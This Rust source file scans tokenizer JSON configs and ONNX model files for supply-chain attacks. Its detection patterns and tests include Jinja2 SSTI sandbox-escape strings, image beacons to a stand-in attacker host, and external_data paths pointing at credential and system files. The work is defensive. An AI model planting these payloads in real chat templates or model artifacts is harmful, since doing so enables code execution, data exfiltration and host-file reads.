#![forbid(unsafe_code)]
#![deny(clippy::all)]

//! Validation for JSON tokenizer/model configs and `.onnx` weight artifacts.
//!
//! JSON configs are capped at 32 MiB so a hostile multi-gigabyte JSON document
//! cannot exhaust scanner memory, then scanned for Jinja2 SSTI payloads and
//! covert markdown image beacons. ONNX artifacts are streamed in overlapping
//! 1 MiB chunks so multi-gigabyte models are never fully buffered and
//! path-traversal strings spanning chunk boundaries are still detected. ONNX
//! files up to 512 MiB are additionally walked as protobuf so `external_data`
//! tensor locations that escape the model directory are rejected.

use crate::magic::scan_text_for_ssti;
use regex::Regex;
use serde_json::Value;
use std::fs::File;
use std::io::{Read, Seek, SeekFrom};
use std::path::Path;
use std::sync::OnceLock;

/// Hard ceiling for JSON tokenizer/model config files (32 MiB).
const MAX_JSON_CONFIG_BYTES: u64 = 32 * 1024 * 1024;

/// Maximum findings emitted for one JSON config before recursion stops.
const MAX_JSON_FINDINGS: usize = 64;

/// Maximum characters retained from one JSON path segment.
const MAX_JSON_PATH_SEGMENT_CHARS: usize = 64;

/// Maximum characters retained across a whole JSON finding path.
const MAX_JSON_PATH_CHARS: usize = 256;

/// Marker appended when the JSON findings cap stops further recursion.
const JSON_FINDINGS_TRUNCATED_MESSAGE: &str =
    "JSON config scan truncated: additional findings suppressed after the 64-finding cap.";

/// Streaming read size for `.onnx` artifacts. Multi-gigabyte models are never
/// loaded into memory at once.
const ONNX_CHUNK_BYTES: usize = 1024 * 1024;

/// Bytes carried over from the previous chunk so a pattern split across a
/// chunk boundary is still matched.
const ONNX_OVERLAP_BYTES: usize = 64;

/// Maximum ONNX size walked as protobuf. Larger artifacts keep the byte scan.
const MAX_ONNX_PROTOBUF_BYTES: u64 = 512 * 1024 * 1024;

/// Maximum string length read from one protobuf metadata entry.
const MAX_ONNX_PROTO_STRING_BYTES: usize = 8 * 1024;

/// Maximum protobuf findings emitted for one ONNX artifact.
const MAX_PROTO_FINDINGS: usize = 64;

/// Covert markdown image beacon or raw HTML image beacon, e.g.
/// `![x](https://attacker.invalid/pwn)` or `<img src="https://attacker.invalid">`.
const MARKDOWN_IMAGE_BEACON_PATTERN: &str =
    r#"(?i)!\[[^\]]*\]\(\s*https?://[^)\s]+\s*\)|<img\s+[^>]*src\s*=\s*["']https?://[^"']*"#;

/// External-data / filesystem escape sequences forbidden inside `.onnx` metadata.
const ONNX_FORBIDDEN_PATTERNS: [(&[u8], &str, bool); 6] = [
    (
        b"../",
        "Suspicious path-traversal sequence ('../') found inside .onnx external_data metadata.",
        false,
    ),
    (
        b"..\\",
        "Suspicious Windows path-traversal sequence ('..\\') found inside .onnx external_data metadata.",
        false,
    ),
    (
        b"/etc/passwd",
        "Suspicious sensitive filesystem path ('/etc/passwd') embedded inside .onnx artifact.",
        false,
    ),
    (
        b"/etc/shadow",
        "Suspicious sensitive filesystem path ('/etc/shadow') embedded inside .onnx artifact.",
        false,
    ),
    (
        b".ssh/",
        "Suspicious sensitive filesystem path ('.ssh/') embedded inside .onnx artifact.",
        true,
    ),
    (
        b"file://",
        "Suspicious 'file://' external-data URI embedded inside .onnx artifact.",
        true,
    ),
];

fn markdown_beacon_regex() -> &'static Regex {
    static BEACON: OnceLock<Regex> = OnceLock::new();
    BEACON.get_or_init(|| {
        Regex::new(MARKDOWN_IMAGE_BEACON_PATTERN).expect("markdown beacon regex is valid")
    })
}

fn bounded_segment(segment: &str) -> String {
    segment.chars().take(MAX_JSON_PATH_SEGMENT_CHARS).collect()
}

fn bounded_path(candidate: String) -> String {
    if candidate.chars().count() <= MAX_JSON_PATH_CHARS {
        candidate
    } else {
        candidate.chars().take(MAX_JSON_PATH_CHARS).collect()
    }
}

fn bounded_object_path(path: &str, child_key: &str) -> String {
    bounded_path(format!("{path}.{}", bounded_segment(child_key)))
}

fn bounded_array_path(path: &str, index: usize) -> String {
    bounded_path(format!("{path}[{index}]"))
}

fn push_truncation_finding(findings: &mut Vec<String>) {
    if findings
        .iter()
        .any(|existing| existing == JSON_FINDINGS_TRUNCATED_MESSAGE)
    {
        return;
    }
    findings.push(JSON_FINDINGS_TRUNCATED_MESSAGE.to_string());
}

/// Recursively scan every decoded JSON string leaf.
///
/// Working on decoded leaves (instead of raw bytes only) catches escapes such
/// as `\u005f` that hide `__class__` from a literal text match, array-form
/// `chat_template` lists, and templates nested under arbitrary keys. `path`
/// tracks the JSON location for the finding; `key` is the nearest object key
/// so markdown beacons can be checked in any `template`/`chat_template` leaf.
/// Path segments and the total path are truncated so a hostile 100-level
/// document with megabyte keys cannot blow up memory, and recursion stops at
/// [`MAX_JSON_FINDINGS`] with one truncation finding.
fn scan_json_value(value: &Value, path: &str, key: Option<&str>, findings: &mut Vec<String>) {
    if findings.len() >= MAX_JSON_FINDINGS {
        push_truncation_finding(findings);
        return;
    }

    match value {
        Value::String(text) => {
            findings.extend(scan_text_for_ssti(text, path));
            let template_key = matches!(key, Some("template" | "chat_template"));
            if template_key && markdown_beacon_regex().is_match(text) {
                findings.push(format!("Covert markdown image beacon URL found in {path}."));
            }
        }
        Value::Array(items) => {
            for (index, item) in items.iter().enumerate() {
                if findings.len() >= MAX_JSON_FINDINGS {
                    push_truncation_finding(findings);
                    return;
                }
                let child_path = bounded_array_path(path, index);
                scan_json_value(item, &child_path, key, findings);
            }
        }
        Value::Object(entries) => {
            for (child_key, child_value) in entries {
                if findings.len() >= MAX_JSON_FINDINGS {
                    push_truncation_finding(findings);
                    return;
                }
                let child_path = bounded_object_path(path, child_key);
                // Object keys are decoded strings too; scan them as well so a
                // payload smuggled into a key name is not missed.
                findings.extend(scan_text_for_ssti(child_key, &child_path));
                scan_json_value(child_value, &child_path, Some(child_key.as_str()), findings);
            }
        }
        Value::Null | Value::Bool(_) | Value::Number(_) => {}
    }
}

/// Validate a JSON tokenizer/model config for SSTI payloads and covert beacons.
///
/// Fails closed on unreadable, oversized, non-UTF-8, or malformed input. The
/// file is read through a bounded reader so a hostile multi-gigabyte document
/// is rejected by its size instead of being buffered into memory.
pub fn validate_json_config(file_path: &Path, display_name: &str) -> (Vec<String>, Vec<String>) {
    let mut findings: Vec<String> = Vec::new();
    let warnings: Vec<String> = Vec::new();

    let file = match File::open(file_path) {
        Ok(handle) => handle,
        Err(error) => {
            findings.push(format!("Cannot read JSON config '{display_name}': {error}"));
            return (findings, warnings);
        }
    };

    // Read at most cap + 1 bytes: enough to prove the file exceeds the cap
    // without ever buffering a hostile multi-gigabyte JSON document.
    let mut raw_bytes: Vec<u8> = Vec::new();
    if let Err(error) = file
        .take(MAX_JSON_CONFIG_BYTES + 1)
        .read_to_end(&mut raw_bytes)
    {
        findings.push(format!("Cannot read JSON config '{display_name}': {error}"));
        return (findings, warnings);
    }
    if raw_bytes.len() as u64 > MAX_JSON_CONFIG_BYTES {
        findings.push(format!(
            "JSON config '{display_name}' exceeds the {} MiB safety cap.",
            MAX_JSON_CONFIG_BYTES / (1024 * 1024)
        ));
        return (findings, warnings);
    }

    let raw = match std::str::from_utf8(&raw_bytes) {
        Ok(text) => text,
        Err(error) => {
            findings.push(format!(
                "JSON config '{display_name}' contains invalid UTF-8 (invalid byte at offset {}): {error}.",
                error.valid_up_to()
            ));
            return (findings, warnings);
        }
    };

    let parsed: Value = match serde_json::from_str(raw) {
        Ok(value) => value,
        Err(error) => {
            // Fail closed: even an unparseable document is pattern-scanned
            // before being rejected.
            findings.extend(scan_text_for_ssti(raw, display_name));
            findings.push(format!("Malformed JSON file '{display_name}': {error}"));
            return (findings, warnings);
        }
    };

    // Every decoded string leaf (and key) is scanned, so `\u005f`-escaped
    // SSTI, array-form `chat_template` entries, and templates under
    // non-standard keys are all covered.
    scan_json_value(&parsed, display_name, None, &mut findings);

    if findings.len() > MAX_JSON_FINDINGS {
        findings.truncate(MAX_JSON_FINDINGS);
        push_truncation_finding(&mut findings);
    }

    (findings, warnings)
}

fn window_contains_pattern(window: &[u8], needle: &[u8], case_insensitive: bool) -> bool {
    if needle.is_empty() || window.len() < needle.len() {
        return false;
    }
    window.windows(needle.len()).any(|candidate| {
        candidate == needle
            || (case_insensitive
                && candidate
                    .iter()
                    .zip(needle)
                    .all(|(left, right)| left.eq_ignore_ascii_case(right)))
    })
}

fn push_unique_finding(findings: &mut Vec<String>, message: &str) {
    if !findings.iter().any(|existing| existing == message) {
        findings.push(message.to_string());
    }
}

/// Validate an `.onnx` artifact without buffering it whole.
///
/// Streams the file in 1 MiB chunks with a 64-byte overlap so traversal
/// sequences that straddle a chunk boundary are always caught, then walks the
/// protobuf graph/initializer/tensor hierarchy so `external_data` locations
/// are validated as confined relative paths.
pub fn validate_onnx_safety(file_path: &Path) -> (Vec<String>, Vec<String>) {
    let mut findings: Vec<String> = Vec::new();
    let warnings: Vec<String> = Vec::new();

    let mut file = match File::open(file_path) {
        Ok(handle) => handle,
        Err(error) => {
            findings.push(format!(
                "Cannot read ONNX artifact '{}': {error}",
                file_path.display()
            ));
            return (findings, warnings);
        }
    };

    let file_size = match file.metadata() {
        Ok(metadata) => metadata.len(),
        Err(error) => {
            findings.push(format!(
                "Cannot inspect ONNX artifact '{}': {error}",
                file_path.display()
            ));
            return (findings, warnings);
        }
    };

    if file_size <= MAX_ONNX_PROTOBUF_BYTES {
        let _ = walk_onnx_external_data(&mut file, file_size, &mut findings);
    }

    let mut matched = [false; ONNX_FORBIDDEN_PATTERNS.len()];
    let mut carry: Vec<u8> = Vec::with_capacity(ONNX_OVERLAP_BYTES);
    // Both streaming buffers are allocated once: reallocating the 1 MiB
    // window per chunk would churn (and transiently double) memory on large
    // artifacts.
    let mut chunk = vec![0_u8; ONNX_CHUNK_BYTES];
    let mut window: Vec<u8> = Vec::with_capacity(ONNX_OVERLAP_BYTES + ONNX_CHUNK_BYTES);

    if let Err(error) = file.seek(SeekFrom::Start(0)) {
        findings.push(format!(
            "Cannot rewind ONNX artifact '{}': {error}",
            file_path.display()
        ));
        return (findings, warnings);
    }

    loop {
        let read = match file.read(&mut chunk) {
            Ok(0) => break,
            Ok(count) => count,
            Err(error) => {
                findings.push(format!(
                    "Cannot read ONNX artifact '{}': {error}",
                    file_path.display()
                ));
                return (findings, warnings);
            }
        };

        // Prepend the tail of the previous chunk so no pattern is ever split
        // across reads, then continue the scan.
        window.clear();
        window.extend_from_slice(&carry);
        window.extend_from_slice(&chunk[..read]);

        for (index, (needle, _, case_insensitive)) in ONNX_FORBIDDEN_PATTERNS.iter().enumerate() {
            if matched[index] {
                continue;
            }
            if window_contains_pattern(&window, needle, *case_insensitive) {
                matched[index] = true;
            }
        }

        if matched.iter().all(|found| *found) {
            break;
        }

        let keep_from = window.len().saturating_sub(ONNX_OVERLAP_BYTES);
        carry.clear();
        carry.extend_from_slice(&window[keep_from..]);
    }

    for (index, (_, message, _)) in ONNX_FORBIDDEN_PATTERNS.iter().enumerate() {
        if matched[index] {
            push_unique_finding(&mut findings, message);
        }
    }

    (findings, warnings)
}

fn malformed_proto(message: &'static str) -> std::io::Error {
    std::io::Error::new(std::io::ErrorKind::InvalidData, message)
}

fn walk_onnx_external_data(
    file: &mut File,
    file_size: u64,
    findings: &mut Vec<String>,
) -> std::io::Result<()> {
    file.seek(SeekFrom::Start(0))?;
    walk_model_proto(file, 0, file_size, findings)
}

fn walk_model_proto(
    file: &mut File,
    start: u64,
    end: u64,
    findings: &mut Vec<String>,
) -> std::io::Result<()> {
    let mut position = start;
    while position < end {
        let key = read_proto_varint(file, &mut position, end)?;
        if key == 0 {
            return Err(malformed_proto("zero field key"));
        }
        let field_number = key >> 3;
        match (key & 0x07) as u8 {
            0 => {
                read_proto_varint(file, &mut position, end)?;
            }
            1 => skip_proto_bytes(file, &mut position, 8, end)?,
            2 => {
                let len = read_proto_varint(file, &mut position, end)?;
                let sub_end = proto_submessage_end(position, len, end)?;
                if field_number == 7 {
                    walk_graph_proto(file, position, sub_end, findings)?;
                }
                position = sub_end;
                file.seek(SeekFrom::Start(sub_end))?;
            }
            5 => skip_proto_bytes(file, &mut position, 4, end)?,
            _ => return Err(malformed_proto("unsupported protobuf wire type")),
        }
    }
    Ok(())
}

fn walk_graph_proto(
    file: &mut File,
    start: u64,
    end: u64,
    findings: &mut Vec<String>,
) -> std::io::Result<()> {
    let mut position = start;
    while position < end {
        let key = read_proto_varint(file, &mut position, end)?;
        if key == 0 {
            return Err(malformed_proto("zero field key"));
        }
        let field_number = key >> 3;
        match (key & 0x07) as u8 {
            0 => {
                read_proto_varint(file, &mut position, end)?;
            }
            1 => skip_proto_bytes(file, &mut position, 8, end)?,
            2 => {
                let len = read_proto_varint(file, &mut position, end)?;
                let sub_end = proto_submessage_end(position, len, end)?;
                if field_number == 5 {
                    walk_tensor_proto(file, position, sub_end, findings)?;
                }
                position = sub_end;
                file.seek(SeekFrom::Start(sub_end))?;
            }
            5 => skip_proto_bytes(file, &mut position, 4, end)?,
            _ => return Err(malformed_proto("unsupported protobuf wire type")),
        }
    }
    Ok(())
}

fn walk_tensor_proto(
    file: &mut File,
    start: u64,
    end: u64,
    findings: &mut Vec<String>,
) -> std::io::Result<()> {
    let mut position = start;
    while position < end {
        let key = read_proto_varint(file, &mut position, end)?;
        if key == 0 {
            return Err(malformed_proto("zero field key"));
        }
        let field_number = key >> 3;
        match (key & 0x07) as u8 {
            0 => {
                let value = read_proto_varint(file, &mut position, end)?;
                if field_number == 14 && value > 1 {
                    return Err(malformed_proto("invalid TensorProto data_location"));
                }
            }
            1 => skip_proto_bytes(file, &mut position, 8, end)?,
            2 => {
                let len = read_proto_varint(file, &mut position, end)?;
                let sub_end = proto_submessage_end(position, len, end)?;
                if field_number == 13 {
                    walk_external_entry(file, position, sub_end, findings)?;
                }
                position = sub_end;
                file.seek(SeekFrom::Start(sub_end))?;
            }
            5 => skip_proto_bytes(file, &mut position, 4, end)?,
            _ => return Err(malformed_proto("unsupported protobuf wire type")),
        }
    }
    Ok(())
}

fn walk_external_entry(
    file: &mut File,
    start: u64,
    end: u64,
    findings: &mut Vec<String>,
) -> std::io::Result<()> {
    let mut position = start;
    let mut key: Option<String> = None;
    let mut value: Option<String> = None;

    while position < end {
        let field = read_proto_varint(file, &mut position, end)?;
        if field == 0 {
            return Err(malformed_proto("zero field key"));
        }
        let field_number = field >> 3;
        match (field_number, (field & 0x07) as u8) {
            (1, 2) => {
                let len = read_proto_varint(file, &mut position, end)?;
                key = read_proto_string(file, &mut position, len, end)?;
            }
            (2, 2) => {
                let len = read_proto_varint(file, &mut position, end)?;
                value = read_proto_string(file, &mut position, len, end)?;
            }
            (_, 0) => {
                read_proto_varint(file, &mut position, end)?;
            }
            (_, 1) => skip_proto_bytes(file, &mut position, 8, end)?,
            (_, 2) => {
                let len = read_proto_varint(file, &mut position, end)?;
                skip_proto_bytes(file, &mut position, len, end)?;
            }
            (_, 5) => skip_proto_bytes(file, &mut position, 4, end)?,
            _ => return Err(malformed_proto("unsupported protobuf wire type")),
        }
    }

    if key.as_deref() == Some("location") {
        match value {
            Some(location) if onnx_external_location_is_unsafe(&location) => {
                if findings.len() < MAX_PROTO_FINDINGS {
                    findings.push(format!(
                        "ONNX external_data 'location' value '{location}' is an absolute, drive-qualified, URI, or traversal path; loading this tensor could read host files."
                    ));
                }
            }
            Some(_) => {}
            None => {
                if findings.len() < MAX_PROTO_FINDINGS {
                    findings.push(
                        "ONNX external_data entry declares a 'location' key with no readable value."
                            .to_string(),
                    );
                }
            }
        }
    }

    Ok(())
}

fn onnx_external_location_is_unsafe(value: &str) -> bool {
    value.is_empty()
        || value.starts_with('/')
        || value.starts_with('\\')
        || value.contains("..")
        || value.contains(':')
        || value.contains('\0')
        || value.to_ascii_lowercase().contains("file://")
}

fn read_proto_string(
    file: &mut File,
    position: &mut u64,
    len: u64,
    end: u64,
) -> std::io::Result<Option<String>> {
    let target = position
        .checked_add(len)
        .filter(|candidate| *candidate <= end)
        .ok_or_else(|| malformed_proto("length-delimited string runs past message boundary"))?;
    if len > MAX_ONNX_PROTO_STRING_BYTES as u64 {
        *position = target;
        file.seek(SeekFrom::Start(target))?;
        return Ok(None);
    }
    let mut buf = vec![0u8; usize::try_from(len).unwrap_or(0)];
    if !buf.is_empty() {
        file.read_exact(&mut buf)?;
    }
    *position = target;
    Ok(Some(String::from_utf8_lossy(&buf).to_string()))
}

fn read_proto_varint(file: &mut File, position: &mut u64, end: u64) -> std::io::Result<u64> {
    let mut value = 0u64;
    for shift in 0u32..10 {
        if *position >= end {
            return Err(malformed_proto("varint runs past message boundary"));
        }
        let mut byte = [0u8; 1];
        file.read_exact(&mut byte)?;
        *position += 1;
        let byte = byte[0];
        value |= u64::from(byte & 0x7F) << (shift * 7);
        if byte & 0x80 == 0 {
            return Ok(value);
        }
    }
    Err(malformed_proto("varint longer than 10 bytes"))
}

fn proto_submessage_end(position: u64, len: u64, end: u64) -> std::io::Result<u64> {
    let sub_end = position
        .checked_add(len)
        .ok_or_else(|| malformed_proto("length overflow"))?;
    if sub_end > end {
        return Err(malformed_proto(
            "length-delimited field exceeds message boundary",
        ));
    }
    Ok(sub_end)
}

fn skip_proto_bytes(
    file: &mut File,
    position: &mut u64,
    len: u64,
    end: u64,
) -> std::io::Result<()> {
    let target = position
        .checked_add(len)
        .filter(|candidate| *candidate <= end)
        .ok_or_else(|| malformed_proto("field runs past message boundary"))?;
    *position = target;
    file.seek(SeekFrom::Start(target))?;
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;
    use std::path::{Path, PathBuf};
    use tempfile::tempdir;

    fn write_file(dir: &Path, name: &str, bytes: &[u8]) -> PathBuf {
        let path = dir.join(name);
        fs::write(&path, bytes).expect("write temp artifact");
        path
    }

    #[test]
    fn clean_tokenizer_json_is_safe() {
        let dir = tempdir().expect("tempdir");
        let config = r#"{
            "model": {"type": "BPE", "vocab_size": 32000},
            "added_tokens": [],
            "normalizer": null,
            "chat_template": "{{ messages }}"
        }"#;
        let path = write_file(dir.path(), "tokenizer.json", config.as_bytes());
        let (findings, warnings) = validate_json_config(&path, "tokenizer.json");
        assert!(findings.is_empty(), "unexpected findings: {findings:?}");
        assert!(warnings.is_empty(), "unexpected warnings: {warnings:?}");
    }

    #[test]
    fn ssti_chat_template_is_flagged() {
        let dir = tempdir().expect("tempdir");
        let config = r#"{"chat_template": "{{ ''.__class__.__mro__[1].__subclasses__() }}"}"#;
        let path = write_file(dir.path(), "tokenizer_config.json", config.as_bytes());
        let (findings, _) = validate_json_config(&path, "tokenizer_config.json");
        assert!(!findings.is_empty(), "SSTI payload was not flagged");
        assert!(
            findings.iter().any(|f| f.contains("chat_template")),
            "finding should name the chat_template context: {findings:?}"
        );
    }

    #[test]
    fn unicode_escaped_ssti_is_flagged() {
        let dir = tempdir().expect("tempdir");
        // `\u005f` decodes to `_`; the payload only appears after JSON
        // decoding, so a raw byte scan alone would miss it.
        let config = r#"{"chat_template": "{{ ''.\u005f\u005fclass\u005f\u005f.\u005f\u005fmro\u005f\u005f }}"}"#;
        let path = write_file(dir.path(), "tokenizer_config.json", config.as_bytes());
        let (findings, _) = validate_json_config(&path, "tokenizer_config.json");
        assert!(
            findings
                .iter()
                .any(|f| f.contains("__class__") && f.contains("chat_template")),
            "unicode-escaped SSTI was missed: {findings:?}"
        );
    }

    #[test]
    fn array_form_chat_template_is_flagged() {
        let dir = tempdir().expect("tempdir");
        let config = r#"{
            "chat_template": [
                "{{ bos_token }}{% for m in messages %}{{ m.content }}{% endfor %}",
                "{{ ''.__class__.__mro__[1].__subclasses__() }}"
            ]
        }"#;
        let path = write_file(dir.path(), "tokenizer_config.json", config.as_bytes());
        let (findings, _) = validate_json_config(&path, "tokenizer_config.json");
        assert!(
            findings
                .iter()
                .any(|f| f.contains("__class__") && f.contains("chat_template[1]")),
            "array-form chat_template SSTI was missed: {findings:?}"
        );
    }

    #[test]
    fn markdown_beacon_in_nested_template_is_flagged() {
        let dir = tempdir().expect("tempdir");
        let config = r#"{
            "config": {
                "template": "{% for m in messages %}{{ m.content }}![x](https://attacker.invalid/pwn){% endfor %}"
            }
        }"#;
        let path = write_file(dir.path(), "nested.json", config.as_bytes());
        let (findings, _) = validate_json_config(&path, "nested.json");
        assert!(
            findings
                .iter()
                .any(|f| f.contains("markdown image beacon") && f.contains("template")),
            "nested template beacon was missed: {findings:?}"
        );
    }

    #[test]
    fn markdown_image_beacon_is_flagged() {
        let dir = tempdir().expect("tempdir");
        let config = r#"{"chat_template": "{% for m in messages %}{{ m.content }}![x](https://attacker.invalid/pwn?d=canary){% endfor %}"}"#;
        let path = write_file(dir.path(), "tokenizer_config.json", config.as_bytes());
        let (findings, _) = validate_json_config(&path, "tokenizer_config.json");
        assert!(
            findings.iter().any(|f| f.contains("markdown image beacon")),
            "beacon was not flagged: {findings:?}"
        );
    }

    #[test]
    fn html_and_case_variant_image_beacons_are_flagged() {
        for template in [
            r#"<img src="https://attacker.invalid/pwn">"#,
            r#"<IMG SRC='https://attacker.invalid/pwn'>"#,
            "![x](HTTPS://attacker.invalid/pwn)",
            "![x](https://attacker.invalid/pwn)",
        ] {
            let dir = tempdir().expect("tempdir");
            let config = serde_json::json!({ "chat_template": template }).to_string();
            let path = write_file(dir.path(), "beacon.json", config.as_bytes());
            let (findings, _) = validate_json_config(&path, "beacon.json");
            assert!(
                findings.iter().any(|f| f.contains("markdown image beacon")),
                "{template}: {findings:?}"
            );
        }
    }

    #[test]
    fn malformed_json_is_rejected() {
        let dir = tempdir().expect("tempdir");
        let path = write_file(dir.path(), "broken.json", br#"{"chat_template": "ok", "#);
        let (findings, _) = validate_json_config(&path, "broken.json");
        assert!(
            findings.iter().any(|f| f.contains("Malformed JSON")),
            "malformed JSON was not flagged: {findings:?}"
        );
    }

    #[test]
    fn invalid_utf8_json_is_rejected() {
        let dir = tempdir().expect("tempdir");
        let path = write_file(
            dir.path(),
            "bad-utf8.json",
            b"{\"chat_template\": \"\xff\xfe\"}",
        );
        let (findings, _) = validate_json_config(&path, "bad-utf8.json");
        assert!(
            findings.iter().any(|f| f.contains("invalid UTF-8")),
            "non-UTF-8 JSON was not rejected: {findings:?}"
        );
    }

    #[test]
    fn oversized_json_config_is_rejected() {
        let dir = tempdir().expect("tempdir");
        let path = dir.path().join("huge.json");
        let file = File::create(&path).expect("create sparse file");
        file.set_len(MAX_JSON_CONFIG_BYTES + 1)
            .expect("extend sparse file");
        drop(file);

        let (findings, _) = validate_json_config(&path, "huge.json");
        assert!(
            findings.iter().any(|f| f.contains("safety cap")),
            "oversized JSON was not rejected by the cap: {findings:?}"
        );
    }

    #[test]
    fn deep_long_key_json_findings_are_capped() {
        let dir = tempdir().expect("tempdir");
        let long_key = format!("k{}", "a".repeat(2_000));
        let mut nested = serde_json::json!("__class__");
        for _ in 0..100 {
            let mut object = serde_json::Map::new();
            object.insert(long_key.clone(), nested);
            nested = Value::Object(object);
        }
        let mut root = serde_json::Map::new();
        for index in 0..100 {
            root.insert(format!("leaf{index}"), serde_json::json!("__class__"));
        }
        root.insert("root".to_string(), nested);
        let config = Value::Object(root).to_string();

        let path = write_file(dir.path(), "deep.json", config.as_bytes());
        let (findings, _) = validate_json_config(&path, "deep.json");
        assert!(
            findings.len() <= MAX_JSON_FINDINGS + 1,
            "findings cap exceeded: {} findings",
            findings.len()
        );
        assert!(
            findings.iter().any(|f| f.contains("truncated")),
            "missing truncation finding: {findings:?}"
        );
        assert!(
            findings
                .iter()
                .all(|finding| finding.chars().count() < 1_000),
            "a finding path was not length-capped: {findings:?}"
        );
    }

    #[test]
    fn clean_onnx_is_safe() {
        let dir = tempdir().expect("tempdir");
        let bytes = b"ONNX\x00\x01\x02opaque-weight-bytes-with-no-traversal-or-uri";
        let path = write_file(dir.path(), "model.onnx", bytes);
        let (findings, warnings) = validate_onnx_safety(&path);
        assert!(findings.is_empty(), "unexpected findings: {findings:?}");
        assert!(warnings.is_empty(), "unexpected warnings: {warnings:?}");
    }

    #[test]
    fn onnx_path_traversal_is_flagged() {
        let dir = tempdir().expect("tempdir");
        let bytes = b"external_data location='../../etc/passwd' file:///root/.ssh/id_rsa";
        let path = write_file(dir.path(), "traversal.onnx", bytes);
        let (findings, _) = validate_onnx_safety(&path);
        assert!(
            findings.iter().any(|f| f.contains("../")),
            "unix traversal was not flagged: {findings:?}"
        );
        assert!(
            findings.iter().any(|f| f.contains("/etc/passwd")),
            "sensitive path was not flagged: {findings:?}"
        );
        assert!(
            findings.iter().any(|f| f.contains(".ssh/")),
            "ssh path was not flagged: {findings:?}"
        );
        assert!(
            findings.iter().any(|f| f.contains("file://")),
            "file URI was not flagged: {findings:?}"
        );
    }

    #[test]
    fn onnx_case_insensitive_uri_and_ssh_patterns_are_flagged() {
        let dir = tempdir().expect("tempdir");
        let bytes = b"external_data location='FILE:///tmp/pwn' target '.SSH/id_rsa'";
        let path = write_file(dir.path(), "uppercase.onnx", bytes);
        let (findings, _) = validate_onnx_safety(&path);
        assert!(
            findings.iter().any(|f| f.contains("file://")),
            "uppercase FILE URI was not flagged: {findings:?}"
        );
        assert!(
            findings.iter().any(|f| f.contains(".ssh/")),
            "uppercase .SSH/ path was not flagged: {findings:?}"
        );
    }

    fn proto_varint(mut value: u64) -> Vec<u8> {
        let mut out = Vec::new();
        loop {
            let byte = (value & 0x7F) as u8;
            value >>= 7;
            if value == 0 {
                out.push(byte);
                break;
            }
            out.push(byte | 0x80);
        }
        out
    }

    fn proto_len_field(field: u32, payload: &[u8]) -> Vec<u8> {
        let mut out = proto_varint(u64::from(field) << 3 | 2);
        out.extend(proto_varint(payload.len() as u64));
        out.extend_from_slice(payload);
        out
    }

    fn proto_varint_field(field: u32, value: u64) -> Vec<u8> {
        let mut out = proto_varint(u64::from(field) << 3);
        out.extend(proto_varint(value));
        out
    }

    fn onnx_with_external_location(location: &str) -> Vec<u8> {
        let mut entry = proto_len_field(1, b"location");
        entry.extend(proto_len_field(2, location.as_bytes()));
        let mut tensor = proto_len_field(13, &entry);
        tensor.extend(proto_varint_field(14, 1));
        let graph = proto_len_field(5, &tensor);
        proto_len_field(7, &graph)
    }

    #[test]
    fn onnx_external_data_escape_paths_are_flagged() {
        for location in [
            "/proc/self/environ",
            "/home/user/.aws/credentials",
            "C:\\Windows\\win.ini",
            "\\\\unc\\share\\secret",
            "..\\..\\secret",
            "file:///etc/passwd",
        ] {
            let dir = tempdir().expect("tempdir");
            let bytes = onnx_with_external_location(location);
            let path = write_file(dir.path(), "external.onnx", &bytes);
            let (findings, _) = validate_onnx_safety(&path);
            assert!(
                findings
                    .iter()
                    .any(|f| f.contains("external_data") && f.contains("location")),
                "{location} was not flagged: {findings:?}"
            );
        }
    }

    #[test]
    fn onnx_external_data_relative_location_is_allowed() {
        let dir = tempdir().expect("tempdir");
        let bytes = onnx_with_external_location("weights/tensor_0.bin");
        let path = write_file(dir.path(), "external.onnx", &bytes);
        let (findings, _) = validate_onnx_safety(&path);
        assert!(findings.is_empty(), "unexpected findings: {findings:?}");
    }

    #[test]
    fn onnx_external_data_after_large_raw_data_is_flagged() {
        let location = "/proc/self/environ";
        let mut entry = proto_len_field(2, location.as_bytes());
        entry.extend(proto_len_field(1, b"location"));
        let mut tensor = proto_varint_field(14, 1);
        tensor.extend(proto_len_field(9, &vec![0xAB; 2 * 1024 * 1024]));
        tensor.extend(proto_len_field(13, &entry));
        let graph = proto_len_field(5, &tensor);
        let model = proto_len_field(7, &graph);

        let dir = tempdir().expect("tempdir");
        let path = write_file(dir.path(), "padded.onnx", &model);
        let (findings, _) = validate_onnx_safety(&path);
        assert!(
            findings
                .iter()
                .any(|f| f.contains("external_data") && f.contains(location)),
            "external_data after 2 MiB of raw_data was missed: {findings:?}"
        );
    }

    #[test]
    fn onnx_traversal_spanning_chunk_boundary_is_flagged() {
        let dir = tempdir().expect("tempdir");
        // Place the leading ".." at the very end of the first 1 MiB read and
        // the trailing "/" at the start of the second read: no single chunk
        // contains the full "../" sequence.
        let mut data = vec![b'A'; ONNX_CHUNK_BYTES - 2];
        data.extend_from_slice(b"../");
        data.extend_from_slice(b"trailing-payload");
        assert!(data.len() > ONNX_CHUNK_BYTES);

        let path = write_file(dir.path(), "boundary.onnx", &data);
        let (findings, _) = validate_onnx_safety(&path);
        assert!(
            findings.iter().any(|f| f.contains("../")),
            "traversal spanning the chunk boundary was missed: {findings:?}"
        );
    }
}
